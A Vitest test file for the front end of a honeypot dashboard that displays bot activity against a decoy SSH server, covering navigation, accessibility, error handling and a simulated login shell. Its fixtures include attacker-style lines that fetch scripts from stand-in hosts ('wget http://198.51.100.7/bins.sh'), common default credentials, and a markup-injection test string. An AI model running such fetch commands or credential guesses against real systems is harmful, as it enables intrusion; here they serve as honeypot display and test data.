import { describe, it, expect, vi, beforeEach, afterEach } from "vitest";
import { render, screen, waitFor, fireEvent, within } from "@testing-library/react";
import App from "../App";
import { incidentList } from "../lib/incidents";
import { NAV_PAGES, filterAnchor } from "../lib/pages";
import { PLACES, incidentAnchor } from "../lib/siteSearch";

/**
 * Whole-app wiring. The component tests cover each panel in isolation; this
 * covers the part that isolation cannot — that App requests the right URLs,
 * hands the responses to the right pages, and moves between them by the
 * address.
 */

const SESSION = {
  session_id: "abc123", src_ip: "1.2.3.4", country_iso: "CN", city: "Beijing",
  org: "Chinanet", started_at: "2026-08-16T10:00:00Z", duration_ms: 30000,
  events: 6, commands: 3, logins: 2,
};

function payloadFor(url) {
  if (url.includes("/peers")) {
    return {
      rows: [{ peer_ip: "158.51.96.38", list_count: 41, country_iso: "US", asn: 3356,
               org: "NETINF-TRANSIT-AS", city: null,
               first_seen: "2025-11-27T00:00:00Z", last_seen: "2026-09-26T00:00:00Z" }],
      total: 1930, lists: 163, emptyLists: 46,
      firstSeen: "2025-11-27T00:00:00Z", lastSeen: "2026-09-26T00:00:00Z",
    };
  }
  if (url.includes("/probes")) {
    return {
      threshold: 3, minScore: 3, total: 1,
      rows: [{ command: "systemd-detect-virt; dmidecode", probe_score: 8,
               probe_rules: ["virt-detection-tool", "dmi-identity"],
               total: 4, unique_ips: 2,
               first_seen: "2026-01-01T00:00:00Z", last_seen: "2026-09-01T00:00:00Z" }],
    };
  }
  if (url.includes("/mitre")) return [{ id: "T1105", name: "Ingress Tool Transfer (T1105)", description: "d" }];
  if (url.includes("/sessions/")) {
    return {
      session: { ...SESSION, truncated: false },
      events: [{ timestamp: "2026-08-16T10:00:20Z", command: "wget http://a/b.sh", username: null, password: null, tags: ["T1105"] }],
    };
  }
  if (url.includes("/commands")) return { rows: [{ command: "wget http://a/b.sh", total: 9, unique_ips: 3, tags: ["T1105"] }], total: 1, counts: { T1105: 1 }, allTotal: 1 };
  if (url.includes("/creds/anatomy")) return { attempts: 4, pairs: 1, passwords: 1, usernames: 1, kinds: { same: 0, digits: 4, letters: 0, mixed: 0, empty: 0 }, lengths: [{ length: 6, attempts: 4 }], topUsernames: [{ username: "root", total: 4 }] };
  if (url.includes("/origins/concentration")) return { events: 7, networks: 1, thresholds: [{ share: 0.5, networks: 1 }, { share: 0.8, networks: 1 }, { share: 0.9, networks: 1 }], top: [{ asn: 4134, org: "Chinanet", total: 7, cumulative: 1 }] };
  if (url.includes("/clients")) return { days: 30, sessions: 1, ips: 1, fingerprints: 1, versioned: 1, versionCount: 1, versions: [{ client_version: "SSH-2.0-Go", sessions: 1, ips: 1 }], hassh: [{ hassh: "abcdef0123456789", sessions: 1, ips: 1, countries: 1, networks: 1, client_version: "SSH-2.0-Go" }] };
  if (url.includes("/tunnels")) return { days: 30, requests: 0, sources: 0, destinations: 0, ports: [], hosts: [] };
  if (url.includes("/creds")) return { rows: [{ username: "root", password: "123456", total: 4, unique_ips: 2 }], total: 1 };
  if (url.includes("/files")) return { rows: [{ sha256: "deadbeef", size_bytes: 512, first_seen: "2026-08-16T09:00:00Z", vt_type: "ELF" }], total: 1 };
  if (url.includes("/top-asn")) return { rows: [{ asn: 4134, org: "Chinanet", total: 7, unique_ips: 3 }], total: 1 };
  if (url.includes("/top-countries")) return [{ country_iso: "CN", total: 7, unique_ips: 3 }];
  if (url.includes("/events-per-hour")) return [{ hour: "2026-08-16T09:00:00.000Z", events: 7 }];
  if (url.includes("/summary")) return { attacks24h: 7, peakEvents: 7, peakHour: "2026-08-16T09:00:00.000Z", malwareSamples: 1, uniqueCommands: 1, uniqueCredCount: 1, uniqueIpPercent: 42, lifetimeEvents: 7682319, lifetimeUniqueIps: 24122, lifetimeCountries: 153, firstEventAt: "2025-11-24T11:17:57.647Z" };
  if (url.includes("/history")) return { timezone: "UTC", from: null, to: null, summary: null, days: [] };
  if (url.includes("/status")) return null;
  if (url.includes("/latest")) return [{ timestamp: "2026-08-16T10:00:20Z", src_ip: "1.2.3.4", dest_port: 22, username: null, password: null, command: null, session_id: "abc123", country_iso: "CN", asn: 4134, org: "Chinanet", city: "Beijing" }];
  return [];
}

describe("App", () => {
  let requested;

  beforeEach(() => {
    requested = [];
    window.history.replaceState(null, "", "/");
    global.fetch = vi.fn((url) => {
      requested.push(String(url));
      return Promise.resolve({ ok: true, json: () => Promise.resolve(payloadFor(String(url))) });
    });
  });

  afterEach(() => { vi.restoreAllMocks(); });

  const nav = () => screen.getByRole("navigation", { name: "Questions" });
  const h1 = () => screen.getByRole("heading", { level: 1 });
  const at = (search) => window.history.replaceState(null, "", `/${search}`);

  it("loads the front page's endpoints and renders their data", async () => {
    render(<App />);
    for (const path of ["/latest", "/summary", "/commands", "/creds", "/top-asn", "/events-per-hour", "/mitre", "/sessions/featured"]) {
      await waitFor(() => expect(requested.some((u) => u.includes(path)), `expected a request to ${path}`).toBe(true));
    }
    await waitFor(() => expect(screen.getAllByText(/wget http:\/\/a\/b\.sh/).length).toBeGreaterThan(0));
    expect(screen.getAllByText(/Chinanet/).length).toBeGreaterThan(0);
  });

  it("only fetches what the page shows", async () => {
    render(<App />);
    await screen.findByText(/7\.6 million events/);
    for (const path of ["/payload-hosts", "/peers", "/probes", "/clients", "/top-countries", "/status"]) {
      expect(requested.some((u) => u.includes(path)), `did not expect ${path} on the front page`).toBe(false);
    }
  });

  it("asks once for what two parts of a page both need", async () => {
    render(<App />);
    await screen.findByText(/7\.6 million events/);
    expect(requested.filter((u) => u.endsWith("/summary"))).toHaveLength(1);
    expect(requested.filter((u) => u.endsWith("/origins/concentration"))).toHaveLength(1);
  });

  it("says what the site is and who runs it before any figures", async () => {
    render(<App />);
    expect(h1()).toHaveTextContent("A Raspberry Pi in Finland poses as a badly secured server. This is what breaks in.");
    const main = screen.getByRole("main");
    expect(main).toHaveTextContent("Oskari Kosonen");
    expect(within(main).getByRole("link", { name: "LinkedIn" })).toBeInTheDocument();
    expect(within(main).getByRole("link", { name: "GitHub" })).toBeInTheDocument();
  });

  describe("navigation", () => {
    it("is a row of real links to the five questions", async () => {
      render(<App />);
      const links = within(nav()).getAllByRole("link");
      expect(links.map((l) => l.textContent)).toEqual(NAV_PAGES.map((p) => p.label));
      // A real href, so middle-click opens the page in a new tab.
      expect(links[3]).toHaveAttribute("href", "/?view=left");
      fireEvent.click(links[3]);
      expect(window.location.search).toBe("?view=left");
      expect(within(nav()).getByRole("link", { name: "What they leave" })).toHaveAttribute("aria-current", "page");
      expect(await screen.findByText(/deadbeef/)).toBeInTheDocument();
    });

    it("gives every page one h1 and hands it the focus", async () => {
      render(<App />);
      for (const page of NAV_PAGES) {
        fireEvent.click(within(nav()).getByRole("link", { name: page.label }));
        await waitFor(() => expect(screen.queryByText(page.question)).toBeInTheDocument());
        expect(screen.getAllByRole("heading", { level: 1 })).toHaveLength(1);
        await waitFor(() => expect(h1()).toHaveFocus());
      }
    });

    it("does not take the focus on the first load", async () => {
      render(<App />);
      await screen.findByText(/7\.6 million events/);
      expect(document.body).toHaveFocus();
    });

    it("goes back and forward", async () => {
      render(<App />);
      fireEvent.click(within(nav()).getByRole("link", { name: "What they do" }));
      expect(await screen.findByRole("heading", { level: 1 })).toHaveFocus();
      window.history.back();
      await waitFor(() => expect(window.location.search).toBe(""));
      await waitFor(() => expect(h1()).toHaveTextContent(/^A Raspberry Pi/));
      expect(h1()).toHaveFocus();
    });

    it("leaves one page's filters behind and takes the pick along", async () => {
      at("?view=inside&cmd=wget&tag=T1105&pick=cc:NL");
      render(<App />);
      fireEvent.click(within(nav()).getByRole("link", { name: "Who attacks" }));
      expect(new URLSearchParams(window.location.search).toString()).toBe("view=who&pick=cc%3ANL");
    });

    it("ends every page but the first with the next question", async () => {
      at("?view=running");
      render(<App />);
      const next = await screen.findByRole("link", { name: /^Next: Who is attacking\?/ });
      expect(next).toHaveAttribute("href", "/?view=who");
    });

    it("puts the questions and their answers behind one button on a phone", async () => {
      render(<App />);
      fireEvent.click(screen.getByRole("button", { name: "Questions" }));
      const menu = screen.getByRole("dialog", { name: "Questions" });
      expect(within(menu).getByRole("button", { name: "Close" })).toHaveFocus();
      const running = within(menu).getByRole("link", { name: /How is this built and kept running\?/ });
      expect(running).toHaveTextContent(/things have broken since/);
      expect(within(menu).getByRole("link", { name: "LinkedIn" })).toBeInTheDocument();
      fireEvent.click(running);
      expect(screen.queryByRole("dialog")).toBeNull();
      expect(window.location.search).toBe("?view=running");
    });
  });

  describe("links to the site as it used to be", () => {
    it.each([
      ["activity", "?feed=all", "#now", "overview"],
      ["history", "?view=running", "#year", "running"],
      ["commands", "?view=inside", "", "inside"],
      ["credentials", "?view=guess", "", "guess"],
      ["malware", "?view=left", "", "left"],
      ["origins", "?view=who", "", "who"],
      ["botnet", "?view=who", "#peers", "who"],
      ["status", "?view=running", "#now", "running"],
      ["about", "?view=running", "", "running"],
      ["data", "?view=running", "#data", "running"],
    ])("?view=%s opens %s%s", async (old, search, hash, id) => {
      at(`?view=${old}`);
      render(<App />);
      const page = NAV_PAGES.find((p) => p.id === id);
      if (page) expect(within(nav()).getByRole("link", { name: page.label })).toHaveAttribute("aria-current", "page");
      else expect(h1()).toHaveTextContent(/^A Raspberry Pi/);
      expect(window.location.search).toBe(search);
      expect(window.location.hash).toBe(hash);
      if (hash) await waitFor(() => expect(document.querySelector(hash)).not.toBeNull());
    });

    it("keep their filters", async () => {
      at("?view=commands&cmd=wget");
      render(<App />);
      expect(await screen.findByRole("searchbox")).toHaveValue("wget");
      await waitFor(() => expect(requested.some((u) => u.includes("/commands") && u.includes("search=wget"))).toBe(true));
    });

    it("open where their filter is, when they name no part of the page", async () => {
      const scrolled = vi.spyOn(Element.prototype, "getBoundingClientRect");
      at("?view=origins&origins=asn&asn=4134");
      render(<App />);
      expect(await screen.findByRole("searchbox")).toHaveValue("4134");
      await waitFor(() => expect(scrolled.mock.contexts.some((el) => el.id === "networks")).toBe(true));
    });

    it("lead to the part of the page their filter is about", () => {
      const part = (view, query) => filterAnchor(view, new URLSearchParams(query));
      expect(part("guess", "cred=root")).toBe("pairs");
      expect(part("inside", "tag=T1105")).toBe("commands");
      expect(part("inside", "cmd=&pick=cc:NL")).toBe("");
      expect(part("overview", "cmd=wget")).toBe("");
    });

    it("fall back to the front page when they mean nothing", () => {
      at("?view=nope");
      render(<App />);
      expect(h1()).toHaveTextContent(/^A Raspberry Pi/);
    });
  });

  describe("the browser tab", () => {
    it("names the page", async () => {
      render(<App />);
      await waitFor(() => expect(document.title).toBe("Hunajapannu.fi"));
      fireEvent.click(within(nav()).getByRole("link", { name: "What they try" }));
      await waitFor(() => expect(document.title).toBe("What they try"));
    });

    it("has the page's search and filter, and drops them when it is left", async () => {
      at("?view=inside&tag=T1105&cmd=wget");
      render(<App />);
      await waitFor(() => expect(document.title).toBe("“wget” · T1105"));
      fireEvent.click(within(nav()).getByRole("link", { name: "What they leave" }));
      await waitFor(() => expect(document.title).toBe("What they leave"));
    });

    it("stays short whatever was searched for", async () => {
      // ~24 characters is what a crowded tab bar shows before truncating.
      at("?view=guess&cred=administrator123456");
      render(<App />);
      await waitFor(() => expect(document.title).toMatch(/^“admini.*…” · Credentials$/));
      expect(document.title.length).toBeLessThanOrEqual(24);
    });
  });

  describe("following something", () => {
    it("finds a login that is not among the common ones, and puts it in the table", async () => {
      const rare = { username: "root", password: "v6FHc", total: 194, unique_ips: 47 };
      const common = global.fetch;
      global.fetch = vi.fn((url) =>
        String(url).includes("search=v6FHc")
          ? Promise.resolve({ ok: true, json: () => Promise.resolve({ rows: [{ ...rare, username: "admin" }, rare], total: 2 }) })
          : common(url)
      );
      at("?view=guess&pick=cred:root/v6FHc");
      render(<App />);
      const table = await screen.findByRole("table", { name: "Logins" });
      const link = await within(table).findByRole("link", { name: "root / v6FHc" });
      expect(link).toHaveAttribute("aria-current", "true");
      expect(within(table).queryByRole("link", { name: "admin / v6FHc" })).toBeNull();
      await waitFor(() => expect(bar()).toHaveTextContent("Tried 194 times from 47 addresses."));
    });

    const bar = () => screen.getByText(/^Following/).closest('[role="status"]');

    it("names it, says where else it turns up, and ends on Escape", async () => {
      at("?view=who&pick=cc:NL");
      render(<App />);
      expect(bar()).toHaveTextContent("Following 🇳🇱 Netherlands");
      expect(within(bar()).getByRole("link", { name: "What they leave" })).toHaveAttribute("href", "/?view=left&pick=cc%3ANL#servers");
      expect(within(bar()).queryByRole("link", { name: "Who attacks" })).toBeNull();
      fireEvent.keyDown(document.body, { key: "Escape" });
      expect(screen.queryByText(/^Following/)).toBeNull();
      expect(window.location.search).toBe("?view=who");
    });

    it("lets Escape close a dialog first", async () => {
      at("?pick=asn:14061");
      render(<App />);
      fireEvent.keyDown(document.body, { key: "/" });
      fireEvent.keyDown(document.activeElement, { key: "Escape" });
      await waitFor(() => expect(screen.queryByRole("dialog")).toBeNull());
      expect(bar()).toHaveTextContent("Following AS14061");
    });

    it("ignores a pick that is nonsense", () => {
      at("?pick=toString:x");
      render(<App />);
      expect(screen.queryByText(/^Following/)).toBeNull();
    });

    it("says what the page has loaded about it, and the name if it knows one", async () => {
      at("?pick=asn:4134");
      render(<App />);
      await waitFor(() => expect(bar()).toHaveTextContent("Following Chinanet7 events from 3 addresses."));
    });

    it("does not add a step to the history", async () => {
      render(<App />);
      const link = await screen.findByRole("link", { name: "root / 123456" });
      const before = window.history.length;
      fireEvent.click(link);
      expect(new URLSearchParams(window.location.search).get("pick")).toBe("cred:root/123456");
      expect(window.history.length).toBe(before);
    });
  });

  describe("right now", () => {
    it("shows the events as people, and one by one on request", async () => {
      render(<App />);
      const button = await screen.findByRole("button", { name: /Show the latest \d+ events one by one/ });
      expect(await screen.findByText("Connected without trying to log in.")).toBeInTheDocument();
      fireEvent.click(button);
      expect(window.location.search).toBe("?feed=all");
      expect(await screen.findByRole("table", { name: "Newest events" })).toBeInTheDocument();
    });
  });

  describe("on the Try it page", () => {
    // sha256("123456") = 8d969eef…
    const SUFFIX = "69eef6ecad3c29a3a629280e686cf0c3f5d5a86aff3ca12020c923adc6c92";

    beforeEach(() => {
      window.scrollBy = vi.fn();
      window.scrollTo = vi.fn();
      window.history.replaceState(null, "", "/?view=try");
      const json = (body) => Promise.resolve({ ok: true, json: () => Promise.resolve(body) });
      global.fetch = vi.fn((url) => {
        const u = String(url);
        requested.push(u);
        if (u.includes("/passwords/range/")) return json({ results: [{ suffix: SUFFIX, pairs: 12, attempts: 14469, usernames: ["root"] }] });
        if (u.includes("/commands/lookup")) return json({ exact: { total: 12289, unique_ips: 1867 }, template: null, program: null });
        if (u.includes("/mitre")) return json([{ id: "T1105", name: "Ingress Tool Transfer (T1105)", description: "d", patterns: [{ source: "wget", flags: "i" }] }]);
        if (u.includes("/commands")) return json({ rows: [{ command: "whoami", total: "12289", unique_ips: "1867", tags: [] }], total: 1, counts: {}, allTotal: 1 });
        return json(payloadFor(u));
      });
    });

    const logIn = async (password) => {
      fireEvent.change(await screen.findByLabelText("Password"), { target: { value: password } });
      fireEvent.click(screen.getByRole("button", { name: "Log in" }));
    };
    const type = (line) => {
      fireEvent.change(screen.getByLabelText(/at the prompt/), { target: { value: line } });
      fireEvent.click(screen.getByRole("button", { name: "Run" }));
    };

    it("is one click from the front page, and belongs to a question", async () => {
      window.history.replaceState(null, "", "/");
      render(<App />);
      fireEvent.click(await screen.findByRole("link", { name: "Try breaking in yourself" }));
      expect(window.location.search).toBe("?view=try");
      expect(await screen.findByRole("heading", { level: 2, name: "Log in" })).toBeInTheDocument();
      expect(within(nav()).getByRole("link", { name: "What they do" })).toHaveAttribute("aria-current", "page");
    });

    it("says it is a simulation before asking for anything", async () => {
      render(<App />);
      expect(await screen.findByText(/simulation inside this page/i)).toBeInTheDocument();
      expect(screen.getByText(/commands themselves are not sent/i)).toBeInTheDocument();
    });

    it("turns away a password no bot has tried, and lets in one they have", async () => {
      render(<App />);
      await logIn("a rare one");
      expect(await screen.findByText("Permission denied.")).toBeInTheDocument();
      expect(screen.queryByRole("log")).toBeNull();

      await logIn("123456");
      const log = await screen.findByRole("log");
      expect(log).toHaveTextContent("Bots have tried that password 14,469 times, with 12 usernames.");
    });

    it("sends neither the password, the username nor a command", async () => {
      render(<App />);
      fireEvent.change(await screen.findByLabelText("Username"), { target: { value: "myname" } });
      await logIn("123456");
      await screen.findByRole("log");
      type("cat my-secret-file");
      await screen.findByText(/Bots have run exactly this/);

      const sent = requested.join("\n");
      expect(sent).toMatch(/passwords\/range\/8d9$/m);
      expect(sent).not.toMatch(/123456|myname|my-secret|69eef6ec/);
      expect(sent).toMatch(/commands\/lookup\?sha256=[0-9a-f]{64}&program=cat$/m);
    });

    it("answers a command, says what it does and how common it is", async () => {
      render(<App />);
      await logIn("123456");
      const log = await screen.findByRole("log");
      fireEvent.click(screen.getByRole("button", { name: /^whoami/ }));
      expect(log).toHaveTextContent("Asks which account it is logged in as.");
      expect(await within(log).findByText("Bots have run exactly this 12,289 times, from 1,867 addresses.")).toBeInTheDocument();
      // Done, so no longer suggested.
      expect(screen.queryByRole("button", { name: /^whoami/ })).toBeNull();
    });

    it("recalls earlier commands with the arrow keys", async () => {
      render(<App />);
      await logIn("123456");
      await screen.findByRole("log");
      type("id");
      type("pwd");
      const input = screen.getByLabelText(/at the prompt/);
      fireEvent.keyDown(input, { key: "ArrowUp" });
      expect(input).toHaveValue("pwd");
      fireEvent.keyDown(input, { key: "ArrowUp" });
      fireEvent.keyDown(input, { key: "ArrowUp" });
      expect(input).toHaveValue("id");
      fireEvent.keyDown(input, { key: "ArrowDown" });
      fireEvent.keyDown(input, { key: "ArrowDown" });
      expect(input).toHaveValue("");
    });

    it("keeps the focus on the prompt where there is a keyboard", async () => {
      const realMatchMedia = window.matchMedia;
      window.matchMedia = (query) => ({ ...realMatchMedia(query), matches: query.includes("pointer: fine") });
      try {
        render(<App />);
        await logIn("123456");
        await screen.findByRole("log");
        expect(screen.getByLabelText(/at the prompt/)).toHaveFocus();
        const suggestion = screen.getByRole("button", { name: /^whoami/ });
        suggestion.focus();
        fireEvent.click(suggestion);
        expect(screen.getByLabelText(/at the prompt/)).toHaveFocus();
      } finally {
        window.matchMedia = realMatchMedia;
      }
    });

    it("shows markup a visitor types as text", async () => {
      render(<App />);
      await logIn("123456");
      const log = await screen.findByRole("log");
      type("echo '<img src=x>'");
      expect(within(log).getByText("<img src=x>")).toBeInTheDocument();
      expect(log.querySelector("img")).toBeNull();
    });

    it("ends in a recap that leads to a real session", async () => {
      render(<App />);
      await logIn("123456");
      await screen.findByRole("log");
      type("whoami");
      type("wget http://198.51.100.7/bins.sh");
      await waitFor(() => expect(screen.getAllByText(/Bots have run exactly this/)).toHaveLength(2));
      type("exit");

      expect(await screen.findByRole("heading", { level: 2, name: "What you did" })).toBeInTheDocument();
      expect(screen.getByText(/ran 2 different commands\. All of them have also been run by bots here/)).toBeInTheDocument();
      expect(screen.getByRole("link", { name: "Brings in tools from elsewhere" })).toHaveAttribute("href", "/?view=inside&tag=T1105#techniques");
      fireEvent.click(await screen.findByRole("link", { name: "Open the recorded visit" }));
      expect(window.location.search).toContain("session=abc123");
    });

    it("has the visit waiting for a reader who went to look at something else", async () => {
      render(<App />);
      await logIn("123456");
      await screen.findByRole("log");
      type("cd /tmp");
      fireEvent.click(within(nav()).getByRole("link", { name: "Who attacks" }));
      await waitFor(() => expect(screen.queryByRole("log")).toBeNull());

      at("?view=try");
      fireEvent(window, new PopStateEvent("popstate"));
      const log = await screen.findByRole("log");
      expect(log).toHaveTextContent("root@server:~# cd /tmp");
      expect(await within(log).findByText(/Bots have run exactly this/)).toBeInTheDocument();
      // The machine is as it was left, and the heading and not the prompt has the focus.
      expect(screen.getByLabelText(/root@server:\/tmp#/)).toBeInTheDocument();
      expect(h1()).toHaveFocus();
    });

    it("starts over on request", async () => {
      render(<App />);
      await logIn("123456");
      await screen.findByRole("log");
      type("exit");
      fireEvent.click(await screen.findByRole("button", { name: "Start again" }));
      expect(screen.getByRole("heading", { level: 2, name: "Log in" })).toHaveFocus();
      expect(screen.queryByRole("log")).toBeNull();
    });

    it("still works when the API does not", async () => {
      global.fetch = vi.fn(() => Promise.resolve({ ok: false, status: 500 }));
      vi.spyOn(console, "error").mockImplementation(() => {});
      render(<App />);
      await logIn("anything");
      const log = await screen.findByRole("log");
      expect(log).toHaveTextContent(/could not be looked up/);
      type("uname");
      expect(within(log).getByText("Linux")).toBeInTheDocument();
      expect(await within(log).findByText(/Could not look up/)).toBeInTheDocument();
    });
  });

  describe("freshness", () => {
    it("says so when no event has arrived for a while", async () => {
      // The fixture's newest event is months old.
      render(<App />);
      await waitFor(() => expect(screen.getByText("No new events are arriving")).toHaveAttribute("role", "status"));
      expect(screen.getByText(/^No events for/)).toBeInTheDocument();
    });

    it("keeps its counting to itself while events arrive", async () => {
      const fresh = new Date(Date.now() - 20_000).toISOString();
      global.fetch = vi.fn((url) => {
        const u = String(url);
        const body = u.includes("/latest") ? [{ ...payloadFor(u)[0], timestamp: fresh }] : payloadFor(u);
        return Promise.resolve({ ok: true, json: () => Promise.resolve(body) });
      });
      render(<App />);
      const line = await screen.findByText("Last event 20s ago");
      expect(line).toHaveAttribute("aria-hidden", "true");
      expect(line.closest('[role="status"]')).toBeNull();
    });
  });

  it("says once, calmly, when the whole API is down", async () => {
    // A recruiter landing during an outage should read one explanation, not
    // a red error in every part of the page.
    vi.spyOn(console, "error").mockImplementation(() => {});
    global.fetch = vi.fn(() => Promise.resolve({ ok: false, status: 502 }));
    render(<App />);
    expect(await screen.findByText(/the api is not responding/i)).toBeInTheDocument();
    expect(h1()).toHaveTextContent(/^A Raspberry Pi/);
    await waitFor(() => expect(screen.getAllByText("Not available right now.").length).toBeGreaterThan(0));
    expect(screen.queryByText(/could not load/i)).toBeNull();
  });

  it("keeps rendering when one endpoint fails", async () => {
    vi.spyOn(console, "error").mockImplementation(() => {});
    global.fetch = vi.fn((url) => {
      const u = String(url);
      if (u.includes("/creds?")) return Promise.resolve({ ok: false, status: 500 });
      return Promise.resolve({ ok: true, json: () => Promise.resolve(payloadFor(u)) });
    });
    render(<App />);
    expect(await screen.findByText(/could not load the logins/i)).toBeInTheDocument();
    expect(screen.getAllByText(/wget http:\/\/a\/b\.sh/).length).toBeGreaterThan(0);
  });

  it("carries on without a break-in to show after a quiet week", async () => {
    vi.spyOn(console, "error").mockImplementation(() => {});
    global.fetch = vi.fn((url) => {
      const u = String(url);
      if (u.includes("/featured")) return Promise.resolve({ ok: false, status: 404 });
      return Promise.resolve({ ok: true, json: () => Promise.resolve(payloadFor(u)) });
    });
    render(<App />);
    await screen.findByText(/7\.6 million events/);
    await waitFor(() => expect(screen.queryByText("What does a break-in look like?")).toBeNull());
  });

  it("asks for a page of rows, not thousands", async () => {
    at("?view=inside");
    render(<App />);
    await waitFor(() => expect(requested.some((u) => u.includes("/commands") && u.includes("limit=100"))).toBe(true));
    expect(requested.some((u) => /limit=(3000|1000)/.test(u))).toBe(false);
  });

  describe("the parts of a page that search and links lead to", () => {
    it.each(["overview", "who", "guess", "inside", "left", "running"])("are all on %s", async (view) => {
      at(view === "overview" ? "" : `?view=${view}`);
      render(<App />);
      const anchors = PLACES.filter((p) => p.view === view && p.anchor).map((p) => p.anchor);
      if (view === "running") anchors.push(...incidentList([]).map(incidentAnchor));
      for (const id of anchors) {
        await waitFor(() => expect(document.querySelectorAll(`[id="${id}"]`), `#${id} on ${view}`).toHaveLength(1));
      }
    });
  });

  it("says so when the path leads nowhere, and leads back", async () => {
    window.history.replaceState(null, "", "/wp-login.php?view=who");
    render(<App />);
    expect(h1()).toHaveTextContent("There is no page at this address.");
    await waitFor(() => expect(document.title).toBe("Page not found"));
    const link = within(screen.getByRole("main")).getByRole("link", { name: /What do they leave behind/ });
    expect(link).toHaveAttribute("href", "/?view=left");
    fireEvent.click(link);
    expect(window.location.pathname + window.location.search).toBe("/?view=left");
    await waitFor(() => expect(h1()).toHaveTextContent(/files?/));
  });

  describe("document structure", () => {
    it("starts with a skip link to the one main landmark", () => {
      const { container } = render(<App />);
      const first = container.querySelector("a, button");
      expect(first).toHaveTextContent("Skip to content");
      expect(document.querySelectorAll("main")).toHaveLength(1);
      fireEvent.click(first);
      expect(screen.getByRole("main")).toHaveFocus();
      expect(window.location.hash).toBe("");
    });

    it("keeps the footer outside the main landmark, with the times' zone in it", () => {
      render(<App />);
      const footer = document.querySelector("footer");
      expect(document.querySelector("main").contains(footer)).toBe(false);
      expect(footer).toHaveTextContent(/Times in .*, days in UTC/);
    });
  });

  describe("the machinery behind the attacks", () => {
    it("shows a probe score alongside the rules that produced it", async () => {
      window.history.replaceState(null, "", "/?view=inside");
      render(<App />);
      expect(await screen.findByText("systemd-detect-virt; dmidecode")).toBeInTheDocument();
      const row = screen.getByText("systemd-detect-virt; dmidecode").closest("tr");
      expect(within(row).getByText("8")).toBeInTheDocument();
      // Every rule that counted is in the row, in words and not on hover.
      expect(within(row).getByText("Reads who made the hardware")).toBeInTheDocument();
      expect(row).toHaveTextContent("It also runs a program that can tell a virtual machine from a real one.");
    });
  });
});
